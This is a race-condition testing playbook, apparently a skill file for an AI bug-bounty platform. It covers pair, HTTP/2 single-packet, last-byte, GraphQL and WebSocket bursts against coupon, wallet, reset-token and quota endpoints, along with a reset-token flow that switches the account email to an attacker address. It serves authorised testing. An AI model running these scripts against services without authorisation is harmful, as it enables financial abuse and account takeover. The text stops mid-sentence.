---
name: race-conditions
category: vulnerabilities
aliases: ["race-conditions", "race-condition", "same coupon twice", "double spend parallel requests"]
description: Executable race condition procedure for check-then-write flows, with exact pair, single-packet, last-byte and client-side concurrency blocks, the limit and value overrun tests, a decision tree, false-positive rules, the evidence bar and the platform handoff.
depends_on: [invariant-fuzzing]
---

# Race Conditions

A race condition that is payable is a check and a write that are two decisions instead of one.
Every request is individually valid, so code review and single-request testing both pass; the
sequence is what breaks the invariant. The tester's job is to put two or more of those valid
requests inside the same window and show that the invariant (balance, quota, uniqueness,
authority, order) no longer holds in durable server state.

This file owns the synchronisation mechanics and the per-class tests. Safety and property
discipline belong to `invariant-fuzzing`: it defines the invariants, the bounded sequence and the
rule that a race test uses the minimum parallelism needed. Prioritisation, stop rules and the
point at which a hypothesis is not worth more requests belong to `hunting-decision-logic`.
Request framing, desync and cache windows belong to `http-desync-and-cache`; do not mix a
smuggled request into a race test. Idempotency and replay testing without concurrency belong to
`idempotency`.

The procedure produces three artifacts: the exact competing request set, the state delta with
the arithmetic that should have held, and the interleaving evidence from more than one run.

## Non-destructive discipline

Race testing is authorised state mutation, not load testing. These rules are part of the
method and a violation invalidates the evidence:

- Start with N=2. Scale only after the pair breaks the invariant or the timing shows the window
  is wide enough to need more.
- Cap N at 20-30 requests total per attempt and one burst per endpoint per minute.
- Never add load to widen a window: no large payloads, no garbage collection pressure, no
  parallel unrelated traffic. Choose the request variant whose natural path is already slowest
  (one that triggers an external call, an email, or a file write between check and write).
- Fire the minimum that proves the effect, then stop. Do not drain a balance, exhaust a
  coupon, or leave a counter visibly negative; take the smallest value that shows the arithmetic.
- Use your own test accounts and your own objects. Do not race other users' resources.
- Clean up where the API allows it, and record what could not be cleaned up.
- If the program forbids state change or cross-user effects, or the natural window cannot be
  interleaved with a pair, record the endpoint as `tested-blocked` instead of manufacturing a
  window. A blocked verdict is a valid result.

## Mechanism: the assumption that breaks

| Mechanism | The assumption that breaks | What you see |
|---|---|---|
| Check-then-act split | "Validation and mutation are one decision" | Two requests both pass the check against the same pre-state |
| Read-modify-write | "The counter is atomic" | GET then SET; one increment is lost or one is double-counted |
| Full-object save | "Concurrent updates merge field by field" | The later save overwrites the other request's field |
| Single-use marker | "Used is set when the value is granted" | N grants for one token, coupon or code |
| Limit check outside the constraint | "The database enforces the limit" | App-level count check; N inserts pass, no unique index catches them |
| Optimistic lock without retry | "The version check prevents the update" | Conflict is detected and the update is silently dropped, or accepted |
| Idempotency key scoped wrong | "The key dedupes every attempt" | A replay on another path, verb or principal is treated as new |
| Dedup drops the response | "The second request is rejected" | The side effect already happened; only the response was deduped |
| Distributed lock without fencing | "The lock serialises the writers" | The lock expires mid-write and two winners commit |
| In-process lock | "The mutex protects the row" | Requests land on different application instances |
| Async job guard | "One trigger starts one job" | N triggers before the guard row is written |
| Eventual decoupling | "Service B sees service A's write" | Act in B inside the propagation window, before B checks again |
| Consume after grant | "The token is marked used after login" | Parallel consumption mints N sessions |
| Rate-limit counter update | "The burst is throttled" | Counter write and attack requests interleave inside one window |
| Partial two-phase workflow | "Success is committed after validation" | The success side is visible while validation is still running |

## Discovery signals and high-value targets

Each signal alone is informational; two on the same endpoint justify the tests below.

| Signal | Where to find it | Why it is racy |
|---|---|---|
| Balance, credit, points or transfer endpoint | Wallet, loyalty, data credits | Read-balance then debit is not one decision; parallel debits see the same balance |
| Coupon, promo, gift card or referral claim | Checkout, rewards, growth flows | Single-use check precedes consumption; N parallel requests = N redemptions |
| Like, vote, follow, helpful marker | Social features, polls, articles | "Already acted" is an app check, not a constraint; counts inflate |
| Invitation acceptance, seat purchase | Team and org join flows | Member count is checked, then written; plan seat limit is exceeded |
| Password reset, OTP, magic-link consumption | Auth flows | Token is marked used after the grant; parallel use mints multiple sessions |
| Inventory reservation or ticket purchase | Commerce, ticketing | Stock check then decrement; oversell |
| Free trial or feature activation | SaaS onboarding | "Already activated" flag is written after the grant |
| Withdrawal, payout, refund | Banking, crypto, rewards | Balance validated then debited; drains past the balance |
| API key or token generation | Developer portals | Quota checked then created; per-account key cap exceeded |
| Background job creation | Export, import, report | Job-limit check is app-level; spawns unlimited concurrent jobs |
| Multi-part upload finalize | Object storage, media | Parallel complete calls create duplicate or corrupt objects |
| Multi-step approval or state transition | Admin and finance workflows | The transition guard is weaker than the balance guard |
| Endpoint carrying an idempotency key | Any write API | The key is the trace of a developer who knew ordering was hard |

## Decision tree

```
A state-changing request is in scope and its invariant is named.
|
+- Fire the identical request twice, sequentially.
|  +- The state changes twice -> replay or idempotency bug.
|  |     Stop this file; the concurrency mechanics are not needed.
|  +- The second request is rejected or a no-op
|        -> the single path is guarded; the class is a race.
|
+- Name the invariant before the first parallel request.
|  +- Value: sum of debits and credits, non-negative balance
|  +- Uniqueness: one vote, one claim, one object per principal
|  +- Maximum: seats, quota, key count, job count
|  +- Authority: the object still belongs to the checked owner
|  +- Temporal: step N cannot complete before N-1
|
+- Can you observe the invariant cheaply after each burst?
|  +- No -> find the read path first (ledger, history, count endpoint).
|            Without a read-back, a race is a guess.
|  +- Yes -> measure the natural window (Test 1), then fire the N=2 pair (Test 3).
|
+- Did the pair break the invariant?
|  +- No -> raise N inside the natural window, then try the single-packet
|  |        section, then last-byte. Then stop and record a negative.
|  +- Yes -> confirm durable state, add the sequential negative control,
|            and capture the interleaving from at least two runs (Validating).
|
+- Which transport carries the state change?
|  +- HTTP/2 -> single-packet is the precision tool
|  +- HTTP/1.1 only -> last-byte sync across sockets
|  +- Client-side app -> browser console fetch or WebSocket burst (Test 3, Test 9)
|  +- GraphQL -> alias batching plus cross-channel with REST (Test 9)
|  +- Async worker or webhook -> the trigger is the race, the callback is the proof (Test 8)
|
+- Is the target behind several instances, regions or accounts?
   +- Yes -> the in-process lock is the likely gap; vary the instance and the
              principal, still with the minimum request count (Test 10).
   +- No  -> the database isolation level is the likely gap (Test 5).
```

## Test 1: Name the invariant, find the read path, measure the window

Transcription first. Pull the exact mutation and its response pair from recorded traffic, then
replay it off-platform with a cookie jar so every later variant changes one variable.

```bash
mkdir -p /tmp/race && cd /tmp/race
TARGET="https://target.example"
JAR="jar-victim.txt"

# platform: traffic_search(host="target.example", contains="/api/wallet/transfer", limit=5)
# platform: traffic_get(id="<row id>")  -> the exact method, headers and body to duplicate

curl -sS -D login.headers -o /dev/null -c "$JAR" \
  -X POST "$TARGET/login" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'username=victim@example.test' \
  --data-urlencode 'password=REPLACE_WITH_TEST_PASSWORD'
grep -i '^set-cookie:' login.headers | cut -c1-200

# The read path that reveals the invariant. Find it before you mutate anything.
curl -sS -b "$JAR" "$TARGET/api/wallet" | python3 -m json.tool | tee before.json
```

```bash
# Server clock and processing latency, from the same connection.
curl -sSI -b "$JAR" "$TARGET/api/wallet" | grep -iE '^(date|server-timing|age|x-cache):'

# Window estimate: time the request whose natural path is longest.
# Use a request the server rejects so nothing changes while you measure.
for i in 1 2 3 4 5; do
  curl -sS -o /dev/null -b "$JAR" \
    -X POST "$TARGET/api/wallet/transfer" \
    -H 'Content-Type: application/json' \
    --data '{"amount":999999999,"to":"acct-test-2"}' \
    -w 'start=%{time_starttransfer} total=%{time_total} status=%{http_code}\n'
done
```

Record the spread, not one number: a 30 ms window and a 3 ms window need different N, and a
spread as wide as the median means the client, not the server, is the bottleneck. The curl loop
above is enough when the spread is clear; collect more samples only when it is not.

The invariant must be written as an assertion, not a sentence: `0 <= balance`,
`used == 1 after one claim`, `seats_used <= seats_total`, `job_count == 1 per trigger`.
Write it down, with the read endpoint that evaluates it.

Widen only through the natural path: choose the variant that makes an external call, sends an
email or writes a file between check and write. Fire the pair on a cold cache if the target has
one. If none of that makes a pair possible, record `tested-blocked`; do not add load.

## Test 2: Sequential replay as the negative control

The pair only means something if a sequential duplicate does not already double the effect.
This control separates a race from a replay bug and is required evidence for every later test.

```bash
# Same body twice, then one different body. Read the response and the state each time.
for tag in seq dup dup2; do
  curl -sS -b "$JAR" -o "ctl-$tag.body" -w "$tag status=%{http_code} size=%{size_download}\n" \
    -X POST "$TARGET/api/coupon/redeem" \
    -H 'Content-Type: application/json' \
    --data "{\"code\":\"RACE-TEST-1\",\"client_request_id\":\"$tag\"}"
done
curl -sS -b "$JAR" "$TARGET/api/coupon" -o ctl-state.json
for f in ctl-seq.body ctl-dup.body ctl-dup2.body; do
  printf '%s -> ' "$f"; cut -c1-160 "$f"; echo
done
python3 -m json.tool < ctl-state.json | head -20
```

Three outcomes, each with its own next step:

| Sequential outcome | Reading | Next |
|---|---|---|
| Rejected, state unchanged | The single path is guarded | Continue with the pair race |
| Accepted, state changes each time | Replay is possible without concurrency | Move to `idempotency`; a race adds nothing |
| Accepted but only the response differs | Dedup on the response, side effect still happens | Race the side effect and prove it in the read path |

## Test 3: The pair race (N=2), curl, python3 and browser

The pair is the cheapest real race and settles most endpoints.

```bash
# Coarse pair over curl. Two URLs, same options, one process.
BODY='{"code":"RACE-TEST-1"}'
curl --parallel --parallel-immediate --parallel-max 2 -sS -o /dev/null \
  -w 'status=%{http_code} total=%{time_total}\n' \
  -b "$JAR" -H 'Content-Type: application/json' -X POST --data "$BODY" \
  "$TARGET/api/coupon/redeem" "$TARGET/api/coupon/redeem"
curl -sS -b "$JAR" "$TARGET/api/coupon" | python3 -m json.tool | tee after-pair.json
```

curl gives no guarantee about dispatch order. When the pair has to be tight, pre-connect the
sockets, then release them from one barrier:

```python
# pair.py: pre-handshaked sockets, one barrier, full request set, hashed responses.
import hashlib, socket, ssl, threading, time

HOST, PORT, PATH = "target.example", 443, "/api/coupon/redeem"
BODY = b'{"code":"RACE-TEST-1"}'
COOKIE = "session=REPLACE_WITH_VICTIM_SESSION"
N = 2

REQ = (
    f"POST {PATH} HTTP/1.1\r\nHost: {HOST}\r\n"
    f"Content-Type: application/json\r\nContent-Length: {len(BODY)}\r\n"
    f"Cookie: {COOKIE}\r\nConnection: close\r\n\r\n"
).encode() + BODY

def connect():
    raw = socket.create_connection((HOST, PORT), timeout=10)
    raw.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    return ssl.create_default_context().wrap_socket(raw, server_hostname=HOST)

sockets = [connect() for _ in range(N)]     # TLS done before the window opens
barrier = threading.Barrier(N)
rows, lock = [], threading.Lock()

def fire(i):
    barrier.wait()
    started = time.time()
    sockets[i].sendall(REQ)
    raw = b""
    while True:                             # Connection: close, so EOF ends the response
        chunk = sockets[i].recv(65536)
        if not chunk:
            break
        raw += chunk
    head, _, body = raw.partition(b"\r\n\r\n")
    with lock:
        rows.append((i, round((time.time() - started) * 1000, 1),
                     head.split(b"\r\n")[0].decode(errors="replace"),
                     len(body), hashlib.sha256(body).hexdigest()[:12]))

threads = [threading.Thread(target=fire, args=(i,)) for i in range(N)]
for t in threads:
    t.start()
for t in threads:
    t.join()
for row in sorted(rows):
    print("conn=%d ms=%s status=%r size=%s body_sha=%s" % row)
```

```js
// The same pair from the application's own origin, in the tester browser console.
// cookies are included and the page's own CSRF header logic applies, so the requests
// are byte-identical to the ones the app sends.
const body = JSON.stringify({ code: "RACE-TEST-1" });
const fire = () => fetch("/api/coupon/redeem", {
  method: "POST",
  credentials: "include",
  keepalive: true,
  headers: { "Content-Type": "application/json" },
  body,
}).then(async (r) => ({ status: r.status, text: (await r.text()).slice(0, 120) }));
const rows = await Promise.all(Array.from({ length: 10 }, fire));
console.table(rows);
```

Read the results as a table, not as status codes: count the 2xx responses that represent a
grant, then read the invariant endpoint. Two grants from two requests when one was expected is
the finding. Record the millisecond spread; a pair that is 400 ms apart proves nothing about
atomicity, only that the endpoint is slow.

## HTTP/2 Single-Packet Attack

This section owns the single-packet synchronisation that front-end and desync work delegates
here. It is the precision tool: queue many HTTP/2 requests on one connection, withhold the final
byte of each, then release every final byte in one TCP write. The server parses the requests
within microseconds of each other, so millisecond application locks stop helping. Threaded
clients carry 1-50 ms of jitter per request; single-packet delivery reduces the arrival spread
to the network stack's own tolerance, which is the difference between sometimes hitting the
window and reliably hitting it.

Warm the connection first: send one or two throwaway requests on the same connection so TCP,
TLS and HTTP/2 setup are out of the window. Warm with a request that changes nothing. The same
rule covers any language: pre-open the sockets before the barrier, never inside it (Go blocks
goroutines on a channel broadcast and arms the wait group first for the same reason).

```python
# Turbo Intruder (Burp). Engine.BURP2 is what makes the gate a single packet.
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.BURP2)
    for i in range(30):
        engine.queue(target.req, gate='race1')
    engine.openGate('race1')  # every queued request is released together

def handleResponse(req, interesting):
    table.add(req)
```

```python
# python3 + h2, no Burp. Check the module first: python3 -c 'import h2; print(h2.__version__)'
import socket, ssl
import h2.config, h2.connection

HOST, PORT, PATH = "target.example", 443, "/api/coupon/redeem"
BODY = b'{"code":"RACE-TEST-1"}'
COOKIE = "session=REPLACE_WITH_VICTIM_SESSION"
N = 20

raw = socket.create_connection((HOST, PORT), timeout=15)
raw.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
sock = ssl.create_default_context().wrap_socket(raw, server_hostname=HOST)

conn = h2.connection.H2Connection(config=h2.config.H2Configuration(client_side=True))
conn.initiate_connection()
sock.sendall(conn.data_to_send())

headers = [
    (":method", "POST"), (":authority", HOST), (":scheme", "https"),
    (":path", PATH), ("content-type", "application/json"),
    ("content-length", str(len(BODY))), ("cookie", COOKIE),
]

# Warm-up on the same connection before the race; the response is not inspected.
warm = conn.get_next_available_stream_id()
conn.send_headers(warm, headers, end_stream=False)
conn.send_data(warm, b'{"code":"WARM-UP"}', end_stream=True)
sock.sendall(conn.data_to_send())

pending = []
for _ in range(N):
    sid = conn.get_next_available_stream_id()
    conn.send_headers(sid, headers, end_stream=False)
    sock.sendall(conn.data_to_send())
    conn.send_data(sid, BODY, end_stream=True)
    frame = conn.data_to_send()       # DATA frame that carries END_STREAM
    sock.sendall(frame[:-1])          # hold the final byte of each request
    pending.append(frame[-1:])

sock.sendall(b"".join(pending))       # one write releases every request
print("released", len(pending), "final bytes")
```

Caveats that decide whether the run is honest evidence: TLS records and TCP segmentation may
split the release, so record the send timestamps and the response interleaving rather than
claiming sub-millisecond arrival; a proxy that re-frames HTTP/2 to HTTP/1.1 adds its own
scheduling and can serialise the requests, which shows up as cleanly ordered responses. If the
single-packet burst cannot break an invariant that a pair did not break either, the window is
probably not the constraint; record the negative rather than escalating to bigger bursts.

## HTTP/1.1 last-byte synchronisation

When the target has no HTTP/2, open one socket per request, send every request except its final
byte, then release all final bytes as close together as the language allows. Less precise than
single-packet, still usually enough to defeat an app-level check.

```python
# last_byte.py: one socket per request, everything but the last byte, then release.
import socket, ssl

HOST, PORT, PATH = "target.example", 443, "/api/coupon/redeem"
BODY = b'{"code":"RACE-TEST"}'
COOKIE = "session=REPLACE_WITH_VICTIM_SESSION"
N = 10

REQ = (
    f"POST {PATH} HTTP/1.1\r\nHost: {HOST}\r\n"
    f"Content-Type: application/json\r\nContent-Length: {len(BODY)}\r\n"
    f"Cookie: {COOKIE}\r\nConnection: close\r\n\r\n"
).encode() + BODY

sockets = []
for _ in range(N):
    raw = socket.create_connection((HOST, PORT), timeout=10)
    raw.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    sockets.append(ssl.create_default_context().wrap_socket(raw, server_hostname=HOST))

for s in sockets:
    s.sendall(REQ[:-1])       # the request is complete on the wire except for one byte
for s in sockets:
    s.sendall(REQ[-1:])       # release

for i, s in enumerate(sockets):
    data = s.recv(4096).decode(errors="replace")
    print(i, data.split("\r\n", 1)[0])
    s.close()
```

curl cannot hold a final byte, so a `curl`-only claim for this technique is not evidence. When
the target is HTTP/1.1 and the pair already breaks the invariant, last-byte is unnecessary:
the pair is the finding, and this test only explains why it is reliable.

## Test 4: Limit and quota overrun

Documented limits are the easiest invariant to state and the easiest to prove arithmetic on.
Use the smallest value that shows a breach.

```bash
# Coupon or one-time code: one redemption is allowed, N are attempted.
BODY='{"code":"RACE-TEST-1"}'
curl --parallel --parallel-immediate --parallel-max 5 -sS -o /dev/null \
  -w 'status=%{http_code}\n' \
  -b "$JAR" -H 'Content-Type: application/json' -X POST --data "$BODY" \
  "$TARGET/api/coupon/redeem" "$TARGET/api/coupon/redeem" \
  "$TARGET/api/coupon/redeem" "$TARGET/api/coupon/redeem" \
  "$TARGET/api/coupon/redeem"

# The read path: applied discount, redemption history, coupon state.
curl -sS -b "$JAR" "$TARGET/api/coupon" | python3 -m json.tool
curl -sS -b "$JAR" "$TARGET/api/cart" | python3 -m json.tool
```

| Target | Sequential truth | Race outcome to prove | Read path |
|---|---|---|---|
| Coupon code | One redemption | N redemptions or N discounts applied | Coupon state, order total |
| Vote or like | One per principal per item | Count rises by N | Item counters |
| Invite acceptance | Seats capped at plan tier | `seats_used` above `seats_total` | Team members endpoint |
| Free trial activation | One activation | N activations or N times the duration | Subscription state |
| API key creation | Capped count | Count above cap | Keys list |
| Job creation | One running job per type | N jobs, N emails, N exports | Jobs list, mailbox |
| Withdrawal | Capped by balance | Balance below zero | Ledger, balance |
| Referral claim | One bonus per pair | N bonuses | Credits ledger |

The pair and the trio are the tests; N=30 is for demonstrating reliability after the pair has
already shown the breach, not for finding it. If the pair shows one extra effect and five show
five, the finding is the pair plus the arithmetic, and the larger run is supporting evidence.

## Test 5: Value, counter and ledger races

Value races need two controlled principals and the ledger read path. State the arithmetic
before firing: a balance of B with a request of A is breakable only when `N*A > B` while
`A <= B`.

```bash
# Two test accounts, one holder and one receiver.
JAR_A="jar-a.txt"; JAR_B="jar-b.txt"
# (login for both, as in Test 1)

# Baseline: one transfer that must succeed.
curl -sS -b "$JAR_A" -o /dev/null -w 'baseline status=%{http_code}\n' \
  -X POST "$TARGET/api/wallet/transfer" -H 'Content-Type: application/json' \
  --data '{"amount":1,"to":"acct-test-b","client_request_id":"base-1"}'

# The pair: two transfers that are each affordable, together over the balance.
curl --parallel --parallel-immediate --parallel-max 2 -sS -o /dev/null \
  -w 'pair status=%{http_code}\n' \
  -b "$JAR_A" -H 'Content-Type: application/json' -X POST \
  --data '{"amount":600,"to":"acct-test-b","client_request_id":"race-a"}' \
  --data '{"amount":600,"to":"acct-test-b","client_request_id":"race-b"}' \
  "$TARGET/api/wallet/transfer" "$TARGET/api/wallet/transfer"

# Read both sides: the ledger decides, not the response.
curl -sS -b "$JAR_A" "$TARGET/api/wallet/transactions" | python3 -m json.tool
curl -sS -b "$JAR_B" "$TARGET/api/wallet" | python3 -m json.tool
```

The patterns below are the ones that pay, each with the state pair that proves it:

| Pattern | What to fire together | Proof |
|---|---|---|
| Double withdrawal | Two withdrawals when the balance covers one | Balance below zero, both ledger entries |
| Reward multiplication | N claims of one one-time reward | N credit entries, one claim intent |
| Payment race | Two purchases whose sum exceeds the balance | Both orders paid, balance negative |
| Refund plus re-purchase | Refund and a purchase of the same value | Item retained and money returned |
| Plan upgrade | Upgrade and a payment-bypass variant together | Entitlement granted before payment lands |
| Counter restore | Refund that restores a counter, raced with consumption | Counter restored while the resource is consumed |

A race that only produces a negative balance in a read replica, or a response that disagrees
with the ledger, is not yet a finding: the ledger is the record the program will ask for.

## Test 6: One-time tokens and multi-step workflows

Parallel consumption of one token is a race; mutating a value between issuance and consumption
is its multi-step sibling. Both are proved from the server-side record, never from the client
display.

```bash
# Parallel consumption of one password reset token.
TOKEN="REPLACE_WITH_RESET_TOKEN"
BODY="{\"token\":\"$TOKEN\",\"password\":\"REPLACE_WITH_NEW_PASSWORD\"}"
curl --parallel --parallel-immediate --parallel-max 2 -sS -o /dev/null \
  -w 'consume status=%{http_code}\n' \
  -b "$JAR" -X POST -H 'Content-Type: application/json' --data "$BODY" \
  "$TARGET/api/password/reset/consume" "$TARGET/api/password/reset/consume"

# The server-side record: sessions created, token state, last password change.
curl -sS -b "$JAR" "$TARGET/api/sessions" | python3 -m json.tool
```

```bash
# Authority mutation between steps, on a controlled test account:
# 1. request a reset link for the account's current address
curl -sS -b "$JAR" -X POST "$TARGET/api/password/reset/request" \
  -H 'Content-Type: application/json' --data '{"email":"victim@example.test"}'
# 2. change the account email to an address the attacker controls
curl -sS -b "$JAR" -X POST "$TARGET/api/account/email" \
  -H 'Content-Type: application/json' --data '{"email":"attacker@example.test"}'
# 3. consume the token that was issued for the old address
curl -sS -b "$JAR" -X POST "$TARGET/api/password/reset/consume" \
  -H 'Content-Type: application/json' --data '{"token":"REPLACE_WITH_TOKEN"}'
```

The recording check is the same for every step: which principal is the session bound to after
the transition, and what does the server record say the token was issued to. A flow that
returns 200 but leaves the record consistent is a pass.

The same shape covers OTP consumption, magic links, device-trust enrollment and invitation
acceptance. Test the state transition (`pending` to `approved`, `trial` to `paid`) as well as
value: transition guards are usually weaker than balance guards.

## Test 7: Idempotency and dedup bypass

Idempotency exists because the developer knew ordering is hard; the key is the trace. Three
questions, each a test.

```bash
KEY="race-idem-$(python3 -c 'import uuid; print(uuid.uuid4())')"
BODY='{"amount":10,"to":"acct-test-b"}'

# 1. Same key, same body, concurrently: exactly one effect is the contract.
curl --parallel --parallel-immediate --parallel-max 2 -sS -o /dev/null \
  -w 'same-key status=%{http_code}\n' \
  -b "$JAR" -H 'Content-Type: application/json' -H "Idempotency-Key: $KEY" \
  -X POST --data "$BODY" "$TARGET/api/wallet/transfer" "$TARGET/api/wallet/transfer"

# 2. Same key, different body, sequentially: the key must not be a replay of the first body.
curl -sS -b "$JAR" -o /dev/null -w 'diff-body status=%{http_code}\n' \
  -H 'Content-Type: application/json' -H "Idempotency-Key: $KEY" -X POST \
  --data '{"amount":90,"to":"acct-test-b"}' "$TARGET/api/wallet/transfer"

# 3. Same key on a different path and a different principal: scoping test.
curl -sS -b "$JAR_B" -o /dev/null -w 'other-path status=%{http_code}\n' \
  -H 'Content-Type: application/json' -H "Idempotency-Key: $KEY" -X POST \
  --data "$BODY" "$TARGET/api/wallet/transfer-alt"
```

| Result | Reading |
|---|---|
| Two 2xx and two effects for the same key | Dedup is absent or keyed on something else |
| Two 2xx, one effect | Contract holds; then try the same key on another path or principal |
| One 2xx, one 409, two effects | Dedup on the response while the side effect ran twice |
| 2xx on the second path with the first key | Key scope is path-local, not principal-local |

Also test the cache-before-commit window: fire the duplicate immediately after the create
response, while a write-behind idempotency store may not be written yet. The duplicate is
accepted when the check reads a store the first request has not reached.

## Test 8: Async jobs, workers and duplicate side effects

The trigger is the race; the callback count is the proof. This is where `oob_create` and
`oob_hits` turn a duplicate side effect into a measurement: one intent should produce one
callback, and a race that produces N callbacks is visible without reading app state at all.

```bash
# Mint the callback, then place it where the duplicate side effect will hit it.
# platform: oob_create(purpose="duplicate export-ready callback race", ttl_minutes=15)

curl -sS -b "$JAR" -X POST "$TARGET/api/webhooks" -H 'Content-Type: application/json' \
  --data '{"url":"https://OOB_HOST/oob/TOKEN","events":["export.ready"]}'

# One intent, raced twice. Every request returns 2xx; the callbacks decide.
curl --parallel --parallel-immediate --parallel-max 2 -sS -o /dev/null \
  -w 'export status=%{http_code}\n' \
  -b "$JAR" -X POST -H 'Content-Type: application/json' --data '{}' \
  "$TARGET/api/export" "$TARGET/api/export"

# platform: oob_hits(token="TOKEN", after_id=0, wait_seconds=60)
# Two hits for one logical intent (select the plan once, download once) is the duplicate.
```

```bash
# Worker pickup window: poll the job state while the worker has not consumed the file yet.
# One curl per poll is enough; keep the interval short so the window is visible.
JOB="REPLACE_WITH_JOB_ID"
for i in $(seq 1 12); do
  curl -sS -b "$JAR" -o /dev/null -w "%{time_epoch} %{http_code}\n" \
    "$TARGET/api/export/$JOB"
  sleep 0.25
done
```

Async-specific variants that share one discipline:

- Job creation guard: N triggers before the "already running" row is written.
- Multi-part finalize: race `complete` or `finalize` on one upload, with one part set.
- Filesystem TOCTOU: the web request stages content to disk, an async worker picks it up
  later. The gap between write and pickup is the window; test only with the program's own
  upload surface and clean up the object afterwards.

## Test 9: Rate-limit counters and cross-channel parity

A rate limiter is a counter with a window, and it races like any counter. It also doubles as a
cheap probe of the target's concurrency handling: if the limiter holds atomically, the counter
path is likely atomic elsewhere.

```bash
# Five requests against a documented limit of one per window.
curl --parallel --parallel-immediate --parallel-max 5 -sS -o /dev/null \
  -w 'limit status=%{http_code}\n' \
  -b "$JAR" -X POST "$TARGET/api/reports" -H 'Content-Type: application/json' --data '{}' \
  "$TARGET/api/reports" "$TARGET/api/reports" "$TARGET/api/reports" \
  "$TARGET/api/reports" "$TARGET/api/reports"
```

Test the same decision on every channel that reaches it. Parity is often the bypass: REST is
guarded, GraphQL batches arrive in one request, and WebSocket frames skip the HTTP layer.

```bash
# GraphQL alias batching: N mutations inside one request body.
cat > /tmp/race/gql.json <<'JSON'
{"query":"mutation { a: redeem(code:\"RACE-TEST-1\") { ok } b: redeem(code:\"RACE-TEST-1\") { ok } c: redeem(code:\"RACE-TEST-1\") { ok } }"}
JSON
curl -sS -b "$JAR" -X POST "$TARGET/graphql" \
  -H 'Content-Type: application/json' --data @/tmp/race/gql.json
```

```js
// WebSocket frame burst from the tester browser console, same session.
const ws = new WebSocket("wss://target.example/ws");
const payload = JSON.stringify({ op: "redeem", code: "RACE-TEST-1" });
const replies = [];
ws.onopen = () => { for (let i = 0; i < 10; i++) ws.send(payload); };
ws.onmessage = (event) => {
  replies.push(event.data);
  if (replies.length === 10) { console.table(replies.map((r) => r.slice(0, 100))); ws.close(); }
};
```

A cross-channel pair is stronger than either channel alone: one REST request and one GraphQL
mutation fired together exercise two code paths that both check the same counter, so a lock on
one path does not protect the other. Adapt the pair script to send REQ_A and REQ_B with the same
barrier.

## Test 10: Instances, regions and principals

An in-process lock is only a lock on one process. When the target is load balanced, vary the
instance, not the volume, and keep the request count minimal.

```bash
# Two principals, one intent each: the permission plus the counter must both hold.
# Separate invocations because one curl option set cannot carry two cookie jars;
# the start skew is acceptable for the cross-principal test only.
curl -sS -o /dev/null -w 'a status=%{http_code}\n' -b "$JAR_A" \
  -H 'Content-Type: application/json' -X POST \
  --data '{"resource":"RACE-OBJ-1"}' "$TARGET/api/claim" &
curl -sS -o /dev/null -w 'b status=%{http_code}\n' -b "$JAR_B" \
  -H 'Content-Type: application/json' -X POST \
  --data '{"resource":"RACE-OBJ-1"}' "$TARGET/api/claim" &
wait
```

To reach different instances without volume, vary the host header, a regional hostname, or the
load-balancer cookie the application sets, then look for instance-identifying response headers or
a `via` chain. Requests on different backends each acquire their own in-process lock, which is the
gap this test looks for. Do not scan for instances and do not multiply the burst across regions:
one pair per instance is the ceiling.

## Validating a race

1. The invariant is a boolean or numeric assertion, and the read path that evaluates it is named.
2. The sequential duplicate does not violate it; the concurrent pair does.
3. The violating state is durable and read back from the server, not inferred from a response.
4. The arithmetic is unambiguous: exact amounts, expected total, observed total.
5. The interleaving is recorded: timestamps, connection ids, response order, technique.
6. The result reproduces in three runs, or the flakiness is stated with window and success rate.
7. The test accounts and objects are named, and the cleanup done or owed is listed.

A race that loses every time is a negative with a stated window and N, not a disproof. Record it,
and let planning decide whether another endpoint in the same flow deserves the next attempt.

## False positives

- The invariant is enforced by a unique index or a serializable transaction; the second request
  returns a real conflict and nothing is written.
- The duplicate response is a cached 200 while the write is deduped server-side; read state, not
  status.
- The effect is UI-only, such as a counter recomputed on read; durable state is intact.
- The extra effect comes from a client retry (at-least-once delivery); prove it comes from the
  parallel requests instead.
- A rate limit rejects the excess with an atomic counter; the limiter works and there is no
  breach.
- Your own read path is cached: a stale balance after a correct write looks like duplication.
  Re-read with a cache-busting parameter or a fresh session.
- The two "concurrent" requests were serialized by the client, the proxy or the socket library;
  an ordered stream with one grant is the expected result, not a finding.
- A negative balance after one request that was unaffordable on its own is not a race; that
  would happen sequentially too.

## Chain to impact

| Chain | Steps | Combined impact |
|---|---|---|
| Race plus IDOR | Race to create or modify a resource, then read a neighbour through the authorization gap | Durable access to other principals' objects |
| Race plus business logic | Parallel requests violate the rules the sequential path enforces | Double refund, negative balance, limit bypass |
| Race plus CSRF | The victim's browser fires the parallel requests cross-origin | One victim action amplified into N changes |
| Race plus cache poisoning | Race the write window of a cached decision | Stale privileged response served to other users |
| Race plus session fixation | Race session creation during the auth flow | The attacker's session is promoted before invalidation |
| Race plus MFA bypass | Race token consumption to mint a session before the second-factor write | Session created past the sequential gate |
| Race plus payment bypass | Race plan grant against payment cancellation | Entitlement without confirmed payment |
| Race plus email or webhook | The duplicate side effect delivers a token, invite or callback twice | Duplicate credential delivery, replay window |

The chain justifies the severity: a duplicate coupon is a business-logic finding, a duplicate
withdrawal a financial one, a duplicate session mint account takeover. Write the chain step whose
postcondition you proved, not the one you inferred.

## Evidence bar

The recorder's minimum for a race finding:

- The named invariant, the read path that evaluates it, and the value it should have held.
- The sequential negative control and the concurrent set, raw, same session and same object.
- The synchronization: technique, N, connection count, timestamps, and the client used.
- The server-side state delta for every principal, with the arithmetic.
- The interleaving: response order, server timestamps, request ids, or the ledger rows showing
  the same pre-state read twice.
- Reproducibility: three runs, or the measured window and the successful rate.
- Cleanup state: what remains in the target and what could not be reverted.

Rejected as evidence: a burst with no state read; a delta a sequential duplicate also produces;
response codes without the invariant endpoint; a race proven by response time alone; "the balance
looks wrong" without the ledger; a read replica as the only source; and any run whose request set
is not the one you claim you fired. Keep test-account identifiers, never live user data, in the
evidence.

## Platform execution path

1. `chain-building` with `vulnclass="race-condition"` before the first request, for the
   chain skeleton and the proof bar; `text` matching when the name does not resolve.
2. `program_intel` with `action="scope"`, `platform` and `handle` to confirm the host is in scope
   and the class is payable; `action="detail"` when the policy bounds state change, account
   creation or load. Those rules decide whether this file's tests are allowed at all.
3. `obsidra_test_account` with `action="plan"` and `host` (or `signup_url`) for the registration
